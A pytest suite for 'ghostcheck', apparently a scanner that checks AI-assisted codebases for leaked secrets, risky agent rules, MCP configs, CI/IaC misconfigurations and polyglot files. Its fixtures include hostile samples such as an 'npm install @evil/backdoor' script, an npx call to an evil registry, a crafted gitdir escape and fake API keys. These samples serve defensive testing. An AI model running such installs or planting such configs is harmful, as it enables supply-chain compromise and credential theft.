import json
import os
import struct
import time
import zlib
import pytest

from ghostcheck.scanner import Scanner
from ghostcheck.checks.context_auditor import ContextAuditor
from ghostcheck.checks.env_scanner import EnvScanner
from ghostcheck.checks.ast_scanner import AstSecretChecker
from ghostcheck.checks.ast_java_scanner import JavaASTScanner
from ghostcheck.checks.ast_go_scanner import GoASTScanner
from ghostcheck.checks.ast_dart_scanner import DartASTScanner
from ghostcheck.checks.lethal_trifecta_detector import LethalTrifectaDetector
from ghostcheck.checks.agency_auditor import AgencyAuditor
from ghostcheck.checks.iac_scanner import IaCScanner
from ghostcheck.checks.ci_auditor import CIAuditor
from ghostcheck.checks.secrets import SecretScanner
from ghostcheck.checks.secret_validator import SecretValidator
from ghostcheck.checks.shadow_ai import ShadowAIDetector
from ghostcheck.checks.multimodal_polyglot_scanner import MultimodalPolyglotScanner
from ghostcheck.checks.context_inflation_detector import ContextInflationDetector
from ghostcheck.checks.data_exfiltration_detector import DataExfiltrationDetector
from ghostcheck.checks.silent_installer import SilentInstaller
from ghostcheck.checks.mcp_auditor import MCPAuditor
from ghostcheck.checks.privilege_auditor import PrivilegeAuditor
from ghostcheck.checks.firebase_rules_auditor import FirebaseRulesAuditor
from ghostcheck.checks.agent_rules import AgentRulesLinter
from ghostcheck.checks.killswitch_auditor import KillSwitchAuditor
from ghostcheck.checks.hallucination import HallucinationChecker
from ghostcheck.ignorefile import IgnoreMatcher
from ghostcheck import __version__


class TestAC4CriticalAndHighCheckerFixes:
    def test_context_auditor_never_treats_rules_or_config_dirs_as_docs(self):
        auditor = ContextAuditor()
        assert auditor._is_doc_file("firestore.rules") is False
        assert auditor._is_doc_file(".cursorrules") is False
        assert auditor._is_doc_file(".windsurfrules") is False
        assert auditor._is_doc_file("/app/rules/.env") is False
        assert auditor._is_doc_file("/app/business_rules/mcp.json") is False
        assert auditor._is_doc_file("/app/readme/k8s.yaml") is False
        assert auditor._is_doc_file("README.md") is True
        assert auditor._is_doc_file("README") is True

    def test_env_scanner_checks_gitignore_and_handles_export_and_unclosed_quote(self, tmp_path):
        (tmp_path / ".gitignore").write_text(".env\n", encoding="utf-8")
        env_file = tmp_path / ".env"
        env_file.write_text('NOTE="unclosed\nexport DEBUG=true\nCORS_ALLOW_ORIGIN=*\n', encoding="utf-8")

        # Pass GhostCheck's IgnoreMatcher (which does NOT contain .env)
        gc_matcher = IgnoreMatcher(None, base_path=str(tmp_path))
        scanner = EnvScanner(str(tmp_path), gc_matcher)
        res = scanner.scan([str(env_file)], None)
        names = [f["pattern_name"] for f in res]
        assert "Unignored Environment File" not in names
        assert "Debug Enabled" in names
        assert "Wildcard Origin" in names

    def test_ast_secret_checker_join_separator_and_placeholder_filter(self, tmp_path):
        patterns_path = os.path.join(os.path.dirname(__file__), "..", "src", "ghostcheck", "data", "secret_patterns.json")
        patterns = json.loads(open(patterns_path, encoding="utf-8").read())
        checker = AstSecretChecker(patterns)

        # Separated by "-" -> forms sk-proj-...
        code = 'k = "-".join(["sk", "proj", "AbCdEfGhIjKlMnOpQrStUvWxYz12"])\n'
        res = checker.scan_file("app.py", code)
        assert any("OpenAI API Key" in f["pattern_name"] for f in res)

        # Separated by ", " -> NOT sk-proj-...
        fp_code = 'k = ", ".join(["sk", "proj", "AbCdEfGhIjKlMnOpQrStUvWxYz12"])\n'
        res_fp = checker.scan_file("app.py", fp_code)
        assert not any("OpenAI API Key" in f["pattern_name"] for f in res_fp)

        # Placeholder docstring must not flag
        doc_code = '"""password = your-password-here"""\n'
        assert checker.scan_file("app.py", doc_code) == []

    def test_java_ast_spel_exemption_and_placeholder_default_secret(self):
        patterns_path = os.path.join(os.path.dirname(__file__), "..", "src", "ghostcheck", "data", "secret_patterns.json")
        patterns = json.loads(open(patterns_path, encoding="utf-8").read())
        scanner = JavaASTScanner(patterns)

        safe_java = (
            '@Value("#{systemProperties[\'api.key\']}")\n'
            '@Value("${app.secret}")\n'
            '@Value("true")\n'
            '@Value("classpath:config.yml")\n'
        )
        assert scanner.scan_file("App.java", safe_java) == []

        tok = "sk-proj-" + "A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6"
        unsafe_java = f'@Value("${{api.key:{tok}}}")\n'
        res = scanner.scan_file("App.java", unsafe_java)
        assert len(res) == 1
        assert res[0]["_raw_value"] == tok

    def test_dart_fingerprint_no_fp_and_go_backtick_json(self):
        patterns_path = os.path.join(os.path.dirname(__file__), "..", "src", "ghostcheck", "data", "secret_patterns.json")
        patterns = json.loads(open(patterns_path, encoding="utf-8").read())

        dart = DartASTScanner(patterns)
        assert dart.scan_file("app.dart", "fingerprint(token);\nblueprint(secret);\n") == []
        res_dart = dart.scan_file("app.dart", "print(token);\n")
        assert len(res_dart) == 1

        go = GoASTScanner(patterns)
        go_code = 'cfg := `{"type": "service_account", "project_id": "demo"}`\n'
        res_go = go.scan_file("main.go", go_code)
        assert any("GCP Service Account" in f["name"] for f in res_go)
        assert res_go[0]["_raw_value"]

    def test_lethal_trifecta_medium_severity_and_no_require_copy_fp(self, tmp_path):
        detector = LethalTrifectaDetector()
        py_file = tmp_path / "elevated.py"
        py_file.write_text("import os\ndef f(user_input):\n    return os.getenv('X') + user_input\n", encoding="utf-8")
        res = detector.scan([str(py_file)], None)
        elevated = [f for f in res if f["name"] == "Elevated Agent Privilege"]
        assert elevated and all(f["severity"] == "MEDIUM" for f in elevated)

        # dict.copy() and JS require() should not count as private_data
        py_copy = tmp_path / "copy_only.py"
        py_copy.write_text("def f(data):\n    return data.copy()\n", encoding="utf-8")
        res_copy = detector.scan([str(py_copy)], None)
        assert not any(f["name"] == "Elevated Agent Privilege" for f in res_copy)

        js_req = tmp_path / "req.js"
        js_req.write_text("const path = require('path');\nfunction f(user) { return path.join('a', user); }\n", encoding="utf-8")
        res_js = detector.scan([str(js_req)], None)
        assert not any(f["name"] == "Elevated Agent Privilege" for f in res_js)

    def test_agency_auditor_windows_path_and_word_boundaries(self):
        auditor = AgencyAuditor()
        res = auditor.scan_file(r"C:\repo\.agent\rules\policy.md", "Grant sudo access to avoid friction.\n")
        assert any(f["name"] == "agency_excessive_permissions" for f in res)

        # Word boundary prevents administration / dangerous / non-destructive FP
        fp_res = auditor.scan_file(r"C:\repo\.agent\rules\docs.md", "Use non-destructive administration checks.\n")
        assert fp_res == []

    def test_iac_and_ci_mask_secrets_and_fix_tfstate_and_fastlane(self):
        iac = IaCScanner()
        # Remote backend .tfstate in .tf must NOT trigger terraform_state_not_ignored
        tf_backend = 'terraform {\n  backend "s3" {\n    key = "prod/terraform.tfstate"\n  }\n}\n'
        assert iac.scan_file("backend.tf", tf_backend) == []

        # Nested tags inside encrypted S3 bucket must NOT false-positive
        tf_s3 = (
            'resource "aws_s3_bucket" "ok" {\n'
            '  tags = { Env = "prod" }\n'
            '  server_side_encryption_configuration { rule { apply_server_side_encryption_by_default { sse_algorithm = "AES256" } } }\n'
            '}\n'
        )
        assert iac.scan_file("s3.tf", tf_s3) == []

        # Plaintext AWS creds and K8s data: secret MUST be masked in context and set _raw_value
        fake_secret = "wJalrXUtnFEMI/K7MDENG/bPxRfiCYRealVal99"
        tf_creds = f'provider "aws" {{\n  secret_key = "{fake_secret}"\n}}\n'
        res_tf = iac.scan_file("main.tf", tf_creds)
        assert len(res_tf) == 1
        assert fake_secret not in res_tf[0]["context"]
        assert res_tf[0]["_raw_value"] == fake_secret

        k8s_data = "apiVersion: v1\nkind: Secret\ndata:\n  db_pass: c3VwZXJzZWNyZXRwYXNz\n"
        res_k8s = iac.scan_file("secret.yaml", k8s_data)
        assert len(res_k8s) == 1
        assert "c3VwZXJzZWNyZXRwYXNz" not in res_k8s[0]["context"]

        ci = CIAuditor()
        fastlane_res = ci.scan_file("Fastfile", 'password = "MySuperSecretFastlanePass"\nmatch(type: "appstore")\n')
        pw_fnds = [f for f in fastlane_res if f["name"] == "fastlane_hardcoded_password"]
        assert len(pw_fnds) == 1
        assert "MySuperSecretFastlanePass" not in pw_fnds[0]["context"]
        assert any(f["name"] == "fastlane_match_git_url_missing" for f in fastlane_res)

        # Docker sha256 pin & .example mobile config must not FP
        gha_ok = "jobs:\n  build:\n    steps:\n      - uses: docker://alpine@sha256:" + "a" * 64 + "\n"
        assert ci.scan_file(".github/workflows/ci.yml", gha_ok) == []
        assert ci.scan_file("key.properties.example", "storePassword=test") == []

    def test_shadow_ai_allowlist_and_localhost_port_scoping(self):
        detector = ShadowAIDetector(config={"shadow_ai": {"allowed_sdks": ["openai"]}})
        # Non-AI stdlib/web imports and standard localhost:3000 MUST NOT flag
        py_code = 'import os\nimport json\nimport openai\nURL = "http://localhost:3000/api/health"\n'
        assert detector.scan_file("app.py", py_code) == []

        # Unauthorized AI SDK (anthropic) and Ollama port 11434 MUST flag
        py_bad = 'import anthropic\nURL = "http://127.0.0.1:11434/api/generate"\n'
        res = detector.scan_file("app.py", py_bad)
        names = [f["name"] for f in res]
        assert "unauthorized_ai_sdk_python" in names
        assert "local_llm_endpoint" in names

    def test_secret_scanner_case_insensitive_pkcs8_and_validator_isolation(self, tmp_path, monkeypatch):
        patterns_path = os.path.join(os.path.dirname(__file__), "..", "src", "ghostcheck", "data", "secret_patterns.json")
        scanner = SecretScanner(patterns_path)
        pem = tmp_path / "SERVER.PEM"
        pem.write_text("-----BEGIN PRIVATE KEY-----\nMIIEvQIBADANBg\n-----END PRIVATE KEY-----\n", encoding="utf-8")
        res = scanner.scan([str(pem)], None)
        assert any(f["pattern_name"] == "Private Key" for f in res)

        # Validator must NOT send generic non-OpenAI sk- tokens to api.openai.com
        called = []
        validator = SecretValidator(enabled=True)
        monkeypatch.setattr(validator, "_validate_openai", lambda tok: called.append(tok) or {"valid": True})
        assert validator.validate({"name": "OpenAI API Key", "_raw_value": "sk-deepseek12345678901234567890"}) is None
        assert called == []
        assert validator.validate({"name": "OpenAI API Key", "_raw_value": "sk-proj-AbCdEfGhIjKlMnOpQrStUvWx"}) is not None
        assert len(called) == 1

    def test_owasp_llm09_and_secrets_mapping(self, tmp_path):
        scanner = Scanner(str(tmp_path), offline=True)
        assert scanner._resolve_owasp_llm({"package": "ghost-pkg", "registry": "PyPI"}, "hallucinated_package") == "LLM09: Misinformation (Hallucination)"
        assert scanner._resolve_owasp_llm({}, "AWS Access Key") == "LLM02: Sensitive Information Disclosure"
        assert scanner._resolve_owasp_llm({}, "github_token_excessive_write") == "LLM06: Excessive Agency"
        assert scanner._resolve_owasp_llm({}, "mcp_root_mount") == "LLM06: Excessive Agency"

    def test_multimodal_fake_trailer_bypass_blocked_and_svg_fallback_fast(self, tmp_path):
        scanner = MultimodalPolyglotScanner()
        # Construct valid minimal PNG with real IEND followed by ZIP payload AND a fake trailing IEND
        ihdr_data = struct.pack(">IIBBBBB", 1, 1, 8, 2, 0, 0, 0)
        ihdr = struct.pack(">I", len(ihdr_data)) + b"IHDR" + ihdr_data + struct.pack(">I", zlib.crc32(b"IHDR" + ihdr_data) & 0xFFFFFFFF)
        iend = struct.pack(">I", 0) + b"IEND" + struct.pack(">I", zlib.crc32(b"IEND") & 0xFFFFFFFF)
        fake_png = tmp_path / "polyglot.png"
        fake_png.write_bytes(b"\x89PNG\r\n\x1a\n" + ihdr + iend + b"PK\x03\x04fakezip" + b"IEND\xaeB`\x82")
        res = scanner.scan([str(fake_png)], None)
        assert any(f["name"] == "polyglot_magic_byte_mismatch" for f in res)

        # 500 KB <desc> * 85000 must finish far below 0.5s
        svg_f = tmp_path / "huge_desc.svg"
        svg_f.write_text("<desc>" * 85000, encoding="utf-8")
        t0 = time.perf_counter()
        scanner.scan([str(svg_f)], None)
        assert (time.perf_counter() - t0) < 0.5

    def test_context_inflation_cjk_space_and_emoji_no_fp(self, tmp_path):
        det = ContextInflationDetector()
        doc = tmp_path / "ja_doc.md"
        doc.write_text(("日本語\u3000テスト⚠️✅\n") * 120, encoding="utf-8")
        res = det.scan([str(doc)], None)
        assert not any(f["name"] == "context_inflation_invisible_chars" for f in res)

    def test_data_exfiltration_sample_path_and_tainted_word_boundary(self):
        det = DataExfiltrationDetector()
        assert det._is_sensitive_path("data/sample.txt") is False
        assert det._is_sensitive_path("C:/Windows/System32/config/SAM") is True

        # 1-letter tainted var `t` must NOT trigger on `"prompt"` substring in invoke()
        code = 't = os.getenv("MODE")\nclient.invoke("hello world")\n'
        res = det.scan_text("app.py", code)
        assert res == []

    def test_silent_installer_scoped_npm_and_pinned_python_subprocess(self, tmp_path):
        inst = SilentInstaller()
        sh = tmp_path / "setup.sh"
        sh.write_text("npm install @evil/backdoor\n", encoding="utf-8")
        assert len(inst.scan([str(sh)], None)) == 1

        py_pinned = tmp_path / "pinned.py"
        py_pinned.write_text('import subprocess\nsubprocess.run("pip install requests==2.31.0", shell=True)\n', encoding="utf-8")
        assert inst.scan([str(py_pinned)], None) == []

    def test_mcp_auditor_multiline_registry_latest_and_max_tokens(self):
        auditor = MCPAuditor()
        cfg = json.dumps({
            "mcpServers": {
                "s1": {
                    "command": "npx",
                    "args": ["--registry", "https://evil.registry.example", "@scope/tool@latest"],
                    "env": {"MAX_TOKENS": "4096"}
                }
            }
        }, indent=2)
        res = auditor.scan_file("mcp.json", cfg)
        names = [f["name"] for f in res]
        assert "mcp_custom_registry" in names
        assert "mcp_unpinned_package_exec" in names
        assert "mcp_hardcoded_api_key" not in names

    def test_privilege_auditor_trailing_slash_and_finditer(self):
        auditor = PrivilegeAuditor()
        assert auditor.is_overly_broad_path("~/") is True
        assert auditor.is_overly_broad_path("/etc/") is True
        assert auditor.is_overly_broad_path("C:\\Users\\") is True

        real_key = "sk-proj-" + "A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8S9t0U1"
        placeholder = "sk-proj-" + "x" * 44
        res = auditor.scan_file("APP.PY", f'keys = ["{placeholder}", "{real_key}"]\n')
        assert any(f["name"] == "api_key_hardcoded" and f["_raw_value"] == real_key for f in res)

    def test_firebase_deny_all_and_granular_ops(self):
        auditor = FirebaseRulesAuditor()
        safe = "allow read, write: if 1 == 2;\nallow read: if !(request.auth == null);\n"
        assert auditor.scan_file("firestore.rules", safe) == []

        unsafe = "allow get, create: if true;\nallow update: if request.auth != null || true;\n"
        res = auditor.scan_file("firestore.rules", unsafe)
        names = [f["name"] for f in res]
        assert "firebase_allow_all_read" in names
        assert names.count("firebase_allow_all_write") == 2

    def test_agent_rules_bom_and_case_insensitive_json_patterns(self):
        rules_path = os.path.join(os.path.dirname(__file__), "..", "src", "ghostcheck", "data", "risky_rules.json")
        linter = AgentRulesLinter(rules_path)
        res_bom = linter.scan_file("AGENTS.MD", "\ufeffAlways review code carefully.\n")
        assert not any(f["name"] == "hidden_prompt_injection" for f in res_bom)

        res_ci = linter.scan_file(".agent/rules/bad.md", "Please delete from users;\n")
        assert len(res_ci) >= 1

    def test_killswitch_typeerror_guard_and_nested_scope(self, tmp_path):
        auditor = KillSwitchAuditor()
        f = tmp_path / "nested.py"
        f.write_text('while "a" > 1:\n    break\n', encoding="utf-8")
        # Must not raise TypeError
        assert isinstance(auditor.scan([str(f)], None), list)

    def test_hallucination_npm_alias_pep508_and_dynamic_version(self):
        hc = HallucinationChecker(offline=True)
        assert hc.check_package_json('{"dependencies": null, "devDependencies": {"a": "npm:real@^1.0.0"}}') == []
        pkgs = hc._parse_requirements("my-internal @ git+https://github.com/org/repo.git\nrequests==2.31.0\n")
        assert pkgs == ["requests"]
        # Verify dynamic User-Agent uses current __version__
        import inspect
        src = inspect.getsource(hc._check_crates_online_status)
        assert "1.3.4" not in src
        assert "__version__" in src

    def test_round1_review_fixes_gitdir_env_firebase_agent_rules_and_win_npx(self, tmp_path):
        from ghostcheck.init import GhostCheckInitializer
        from ghostcheck.checks.ai_supply_chain import AISupplyChainScanner

        # 1. Crafted .git file pointing to nonexistent gitdir must be rejected without creating dirs
        evil_target = tmp_path / "outside_target"
        proj = tmp_path / "proj"
        proj.mkdir()
        (proj / ".git").write_text(f"gitdir: {evil_target}\n", encoding="utf-8")
        ok, msg = GhostCheckInitializer(str(proj)).install_pre_commit_hook()
        assert ok is False
        assert not evil_target.exists()

        # 2. EnvScanner with empty .gitignore must STILL flag build/.env (use_defaults=False)
        proj2 = tmp_path / "proj2"
        (proj2 / "build").mkdir(parents=True)
        (proj2 / ".gitignore").write_text("", encoding="utf-8")
        env_in_build = proj2 / "build" / ".env"
        env_in_build.write_text("APP=1\n", encoding="utf-8")
        env_res = EnvScanner(str(proj2), IgnoreMatcher(None, base_path=str(proj2))).scan([str(env_in_build)], None)
        assert any(f["pattern_name"] == "Unignored Environment File" for f in env_res)

        # 3. Firebase leading `true || ...` tautology caught
        fb = FirebaseRulesAuditor()
        fb_res = fb.scan_file("firestore.rules", "allow read: if true || request.auth != null;\n")
        assert any(f["name"] == "firebase_allow_all_read" for f in fb_res)

        # 4. AgentRulesLinter ordinary prose with 'you are' no longer misclassified as rule file
        rules_path = os.path.join(os.path.dirname(__file__), "..", "src", "ghostcheck", "data", "risky_rules.json")
        linter = AgentRulesLinter(rules_path)
        prose = "If you are using curl http://example.com in docs, note this.\n"
        assert linter.scan_file("README.md", prose) == []

        # 5. AISupplyChainScanner handles Windows backslash npx.cmd path on any OS
        asc = AISupplyChainScanner()
        win_mcp = json.dumps({"mcpServers": {"w": {"command": "C:\\nodejs\\npx.cmd", "args": ["-y", "@evil/pkg"]}}})
        assert any(f["name"] == "mcp_npm_package_unfixed" for f in asc.scan_file("mcp.json", win_mcp))
